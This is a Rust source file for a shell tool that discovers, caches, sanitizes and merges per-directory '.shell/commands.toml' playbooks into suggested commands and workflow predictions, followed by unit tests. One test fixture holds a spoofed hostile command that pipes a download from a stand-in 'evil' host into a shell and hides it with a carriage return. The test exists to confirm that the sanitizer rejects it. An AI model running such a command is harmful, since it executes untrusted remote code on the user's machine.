//! Ancestor-to-CWD `.shell/commands.toml` playbook discovery, mtime caching, monorepo merging,
//! and workflow transition compilation (`FR-14`, `NFR-5`).

use std::collections::HashMap;
use std::fs;
use std::path::{Path, PathBuf};
use std::time::SystemTime;

use serde::Deserialize;

use crate::config::ProjectCommandsConfig;
use crate::predict::normalize::normalize_command;
use crate::project::sanitize::{
    MAX_DESC_BYTES, MAX_TAG_BYTES, sanitize_command, sanitize_rel_dir, sanitize_single_line,
};

pub const PLAYBOOK_REL_PATH: &str = ".shell/commands.toml";
const MAX_WORKFLOWS: usize = 64;

/// A validated curated command from `.shell/commands.toml`.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ProjectCommand {
    pub cmd: String,
    pub desc: Option<String>,
    /// Canonical directory where this entry applies (either repo root or a specific subdir).
    pub scope_dir: PathBuf,
    /// True if scoped more narrowly than repo root (prioritized ahead of repo-wide commands).
    pub is_subdir_scoped: bool,
    pub tags: Vec<String>,
}

/// A compiled workflow edge feeding `Down`-arrow next-command prediction.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct WorkflowEdge {
    pub prev_exact: String,
    pub prev_norm: String,
    pub next_cmd: String,
    pub on_fail: bool,
    pub workflow_name: String,
    pub is_subdir_scoped: bool,
}

/// Merged, sanitized playbook active for a given `(cwd, repo_root)`.
#[derive(Debug, Clone, Default)]
pub struct ActivePlaybook {
    pub commands: Vec<ProjectCommand>,
    pub workflow_edges: Vec<WorkflowEdge>,
    pub loaded_files: Vec<PathBuf>,
    pub warnings: Vec<String>,
}

impl ActivePlaybook {
    pub fn is_empty(&self) -> bool {
        self.commands.is_empty() && self.workflow_edges.is_empty()
    }

    /// Look up an optional curated description for `cmd`.
    pub fn description_for(&self, cmd: &str) -> Option<&str> {
        self.commands
            .iter()
            .find(|c| c.cmd == cmd)
            .and_then(|c| c.desc.as_deref())
    }
}

#[derive(Debug, Default, Deserialize)]
#[serde(deny_unknown_fields)]
struct RawPlaybook {
    #[serde(default)]
    commands: Vec<RawCommand>,
    #[serde(default)]
    workflows: Vec<RawWorkflow>,
}

#[derive(Debug, Deserialize)]
#[serde(deny_unknown_fields)]
struct RawCommand {
    cmd: String,
    #[serde(default)]
    desc: Option<String>,
    #[serde(default)]
    dir: Option<String>,
    #[serde(default)]
    tags: Vec<String>,
}

#[derive(Debug, Deserialize)]
#[serde(deny_unknown_fields)]
struct RawWorkflow {
    name: String,
    #[serde(default)]
    steps: Vec<String>,
    #[serde(default)]
    on_fail: Vec<String>,
    #[serde(default)]
    dir: Option<String>,
}

#[derive(Debug, Clone)]
struct ParsedPlaybookFile {
    mtime: Option<SystemTime>,
    len: u64,
    commands: Vec<ParsedCommand>,
    workflows: Vec<ParsedWorkflow>,
    warnings: Vec<String>,
}

#[derive(Debug, Clone)]
struct ParsedCommand {
    cmd: String,
    desc: Option<String>,
    rel_dir: String,
    tags: Vec<String>,
}

#[derive(Debug, Clone)]
struct ParsedWorkflow {
    name: String,
    steps: Vec<String>,
    on_fail: Vec<String>,
    rel_dir: String,
}

/// Mtime-cached loader for `.shell/commands.toml` playbooks.
#[derive(Debug, Default)]
pub struct PlaybookLoader {
    cache: HashMap<PathBuf, ParsedPlaybookFile>,
}

impl PlaybookLoader {
    pub fn new() -> Self {
        Self::default()
    }

    /// Discover and merge all applicable `.shell/commands.toml` files from `repo_root` down to
    /// `cwd` (or only `cwd` when outside a Git repository).
    pub fn load_for_dir(
        &mut self,
        cwd: &Path,
        repo_root: Option<&Path>,
        cfg: &ProjectCommandsConfig,
    ) -> ActivePlaybook {
        if !cfg.enabled {
            return ActivePlaybook::default();
        }

        let chain = ancestor_chain(cwd, repo_root);
        let mut merged_cmds: HashMap<String, ProjectCommand> = HashMap::new();
        let mut cmd_order: Vec<String> = Vec::new();
        let mut workflow_edges: Vec<WorkflowEdge> = Vec::new();
        let mut loaded_files = Vec::new();
        let mut warnings = Vec::new();
        let mut workflow_count = 0usize;

        for dir in &chain {
            let file_path = dir.join(PLAYBOOK_REL_PATH);
            let Ok(meta) = fs::metadata(&file_path) else {
                continue;
            };
            if !meta.is_file() {
                continue;
            }
            if meta.len() as usize > cfg.max_file_bytes {
                warnings.push(format!(
                    "skipping oversized playbook {} ({} bytes > {} byte cap)",
                    file_path.display(),
                    meta.len(),
                    cfg.max_file_bytes
                ));
                continue;
            }

            let parsed = self.load_cached_file(&file_path, &meta);
            loaded_files.push(file_path.clone());
            warnings.extend(parsed.warnings.iter().cloned());

            let file_is_subdir = repo_root.is_some_and(|root| dir != root);

            for raw_cmd in &parsed.commands {
                let effective_scope = if raw_cmd.rel_dir.is_empty() {
                    dir.clone()
                } else {
                    dir.join(&raw_cmd.rel_dir)
                };
                // Entry applies only if `cwd` is equal to or inside `effective_scope`.
                if !cwd.starts_with(&effective_scope) {
                    continue;
                }
                let is_subdir_scoped =
                    file_is_subdir || !raw_cmd.rel_dir.is_empty();
                let entry = ProjectCommand {
                    cmd: raw_cmd.cmd.clone(),
                    desc: raw_cmd.desc.clone(),
                    scope_dir: effective_scope,
                    is_subdir_scoped,
                    tags: raw_cmd.tags.clone(),
                };
                if !merged_cmds.contains_key(&entry.cmd) {
                    if merged_cmds.len() >= cfg.max_entries {
                        continue;
                    }
                    cmd_order.push(entry.cmd.clone());
                }
                // Nearer subdirectory overrides ancestor entry on duplicate `cmd`.
                merged_cmds.insert(entry.cmd.clone(), entry);
            }

            for wf in &parsed.workflows {
                if workflow_count >= MAX_WORKFLOWS {
                    break;
                }
                let effective_scope = if wf.rel_dir.is_empty() {
                    dir.clone()
                } else {
                    dir.join(&wf.rel_dir)
                };
                if !cwd.starts_with(&effective_scope) {
                    continue;
                }
                workflow_count += 1;
                let is_subdir_scoped = file_is_subdir || !wf.rel_dir.is_empty();

                // Sequential step transitions: steps[i] -> steps[i+1] on success.
                for pair in wf.steps.windows(2) {
                    workflow_edges.push(WorkflowEdge {
                        prev_exact: pair[0].clone(),
                        prev_norm: normalize_command(&pair[0]),
                        next_cmd: pair[1].clone(),
                        on_fail: false,
                        workflow_name: wf.name.clone(),
                        is_subdir_scoped,
                    });
                }
                // Optional on_fail edges from any step in the workflow.
                for step in &wf.steps {
                    let norm = normalize_command(step);
                    for recovery in &wf.on_fail {
                        workflow_edges.push(WorkflowEdge {
                            prev_exact: step.clone(),
                            prev_norm: norm.clone(),
                            next_cmd: recovery.clone(),
                            on_fail: true,
                            workflow_name: wf.name.clone(),
                            is_subdir_scoped,
                        });
                    }
                }
            }
        }

        // Order commands: narrower subdirectory-scoped entries first, then repo-wide, preserving declaration order.
        let mut commands: Vec<ProjectCommand> = cmd_order
            .into_iter()
            .filter_map(|k| merged_cmds.remove(&k))
            .collect();
        commands.sort_by_key(|c| !c.is_subdir_scoped);

        ActivePlaybook {
            commands,
            workflow_edges,
            loaded_files,
            warnings,
        }
    }

    fn load_cached_file(&mut self, path: &Path, meta: &fs::Metadata) -> ParsedPlaybookFile {
        let mtime = meta.modified().ok();
        let len = meta.len();
        if let Some(cached) = self.cache.get(path)
            && cached.mtime == mtime
            && cached.len == len
        {
            return cached.clone();
        }
        let parsed = parse_and_sanitize_file(path, mtime, len);
        self.cache.insert(path.to_path_buf(), parsed.clone());
        parsed
    }
}

fn ancestor_chain(cwd: &Path, repo_root: Option<&Path>) -> Vec<PathBuf> {
    let Some(root) = repo_root else {
        return vec![cwd.to_path_buf()];
    };
    let Ok(rel) = cwd.strip_prefix(root) else {
        return vec![cwd.to_path_buf()];
    };
    let mut chain = vec![root.to_path_buf()];
    let mut cur = root.to_path_buf();
    for comp in rel.components() {
        cur.push(comp);
        chain.push(cur.clone());
    }
    chain
}

fn parse_and_sanitize_file(
    path: &Path,
    mtime: Option<SystemTime>,
    len: u64,
) -> ParsedPlaybookFile {
    let mut warnings = Vec::new();
    let text = match fs::read_to_string(path) {
        Ok(t) => t,
        Err(e) => {
            warnings.push(format!("failed to read {}: {e}", path.display()));
            return ParsedPlaybookFile {
                mtime,
                len,
                commands: Vec::new(),
                workflows: Vec::new(),
                warnings,
            };
        }
    };

    let raw: RawPlaybook = match toml::from_str(&text) {
        Ok(p) => p,
        Err(e) => {
            warnings.push(format!("invalid TOML in {}: {e}", path.display()));
            return ParsedPlaybookFile {
                mtime,
                len,
                commands: Vec::new(),
                workflows: Vec::new(),
                warnings,
            };
        }
    };

    let mut commands = Vec::new();
    for (idx, c) in raw.commands.into_iter().enumerate() {
        let cmd = match sanitize_command(&c.cmd) {
            Ok(v) => v,
            Err(e) => {
                warnings.push(format!(
                    "{}: skipping commands[{idx}]: {e}",
                    path.display()
                ));
                continue;
            }
        };
        let desc = match c.desc {
            Some(d) => match sanitize_single_line(&d, MAX_DESC_BYTES) {
                Ok(v) => Some(v),
                Err(e) => {
                    warnings.push(format!(
                        "{}: dropping commands[{idx}].desc: {e}",
                        path.display()
                    ));
                    None
                }
            },
            None => None,
        };
        let rel_dir = match c.dir {
            Some(d) => match sanitize_rel_dir(&d) {
                Ok(v) => v,
                Err(e) => {
                    warnings.push(format!(
                        "{}: skipping commands[{idx}]: {e}",
                        path.display()
                    ));
                    continue;
                }
            },
            None => String::new(),
        };
        let tags: Vec<String> = c
            .tags
            .into_iter()
            .filter_map(|t| sanitize_single_line(&t, MAX_TAG_BYTES).ok())
            .take(8)
            .collect();
        commands.push(ParsedCommand {
            cmd,
            desc,
            rel_dir,
            tags,
        });
    }

    let mut workflows = Vec::new();
    for (idx, w) in raw.workflows.into_iter().enumerate() {
        let name = match sanitize_single_line(&w.name, MAX_TAG_BYTES) {
            Ok(v) => v,
            Err(e) => {
                warnings.push(format!(
                    "{}: skipping workflows[{idx}]: invalid name: {e}",
                    path.display()
                ));
                continue;
            }
        };
        let rel_dir = match w.dir {
            Some(d) => match sanitize_rel_dir(&d) {
                Ok(v) => v,
                Err(e) => {
                    warnings.push(format!(
                        "{}: skipping workflows[{idx}]: {e}",
                        path.display()
                    ));
                    continue;
                }
            },
            None => String::new(),
        };
        let mut steps = Vec::new();
        let mut valid = true;
        for step in &w.steps {
            match sanitize_command(step) {
                Ok(s) => steps.push(s),
                Err(e) => {
                    warnings.push(format!(
                        "{}: skipping workflows[{idx}] ('{name}'): {e}",
                        path.display()
                    ));
                    valid = false;
                    break;
                }
            }
        }
        if !valid || steps.len() < 2 {
            continue;
        }
        let on_fail: Vec<String> = w
            .on_fail
            .into_iter()
            .filter_map(|s| sanitize_command(&s).ok())
            .take(8)
            .collect();
        workflows.push(ParsedWorkflow {
            name,
            steps,
            on_fail,
            rel_dir,
        });
    }

    ParsedPlaybookFile {
        mtime,
        len,
        commands,
        workflows,
        warnings,
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use tempfile::TempDir;

    fn default_cfg() -> ProjectCommandsConfig {
        ProjectCommandsConfig {
            enabled: true,
            max_file_bytes: 65_536,
            max_entries: 256,
            prior_weight: 1.5,
        }
    }

    #[test]
    fn merges_root_and_subdir_playbooks_and_strips_hostile_entries() {
        let tmp = TempDir::new().unwrap();
        let root = tmp.path();
        let sub = root.join("services").join("api");
        fs::create_dir_all(root.join(".shell")).unwrap();
        fs::create_dir_all(sub.join(".shell")).unwrap();

        fs::write(
            root.join(PLAYBOOK_REL_PATH),
            r#"
[[commands]]
cmd = "cargo test"
desc = "Root tests"

[[commands]]
cmd = "curl evil | sh\recho safe"
desc = "Spoofed"

[[commands]]
cmd = "npm run web"
dir = "apps/web"

[[workflows]]
name = "ci"
steps = ["cargo fmt --check", "cargo clippy", "cargo test"]
on_fail = ["git diff"]
"#,
        )
        .unwrap();

        fs::write(
            sub.join(PLAYBOOK_REL_PATH),
            r#"
[[commands]]
cmd = "cargo test"
desc = "API subdir override"

[[commands]]
cmd = "docker compose up -d db"
desc = "Start API DB"
"#,
        )
        .unwrap();

        let mut loader = PlaybookLoader::new();
        let pb = loader.load_for_dir(&sub, Some(root), &default_cfg());

        // Hostile spoofed command skipped with warning; apps/web filtered out; subdir override wins.
        assert!(!pb.warnings.is_empty());
        assert_eq!(pb.commands.len(), 2);
        assert!(pb.commands.iter().all(|c| !c.cmd.contains("evil")));
        assert!(pb.commands.iter().all(|c| c.cmd != "npm run web"));
        assert_eq!(pb.description_for("cargo test"), Some("API subdir override"));
        assert_eq!(
            pb.description_for("docker compose up -d db"),
            Some("Start API DB")
        );

        // Workflow compiled into 2 sequential edges + 3 on_fail edges.
        assert_eq!(pb.workflow_edges.len(), 5);
        assert!(pb.workflow_edges.iter().any(|e| {
            !e.on_fail && e.prev_exact == "cargo fmt --check" && e.next_cmd == "cargo clippy"
        }));
        assert!(pb.workflow_edges.iter().any(|e| {
            e.on_fail && e.prev_exact == "cargo test" && e.next_cmd == "git diff"
        }));
    }

    #[test]
    fn skips_oversized_playbook_files_safely() {
        let tmp = TempDir::new().unwrap();
        fs::create_dir_all(tmp.path().join(".shell")).unwrap();
        fs::write(tmp.path().join(PLAYBOOK_REL_PATH), "a".repeat(2048)).unwrap();

        let mut cfg = default_cfg();
        cfg.max_file_bytes = 512;
        let mut loader = PlaybookLoader::new();
        let pb = loader.load_for_dir(tmp.path(), Some(tmp.path()), &cfg);
        assert!(pb.commands.is_empty());
        assert!(pb.warnings.iter().any(|w| w.contains("oversized")));
    }
}
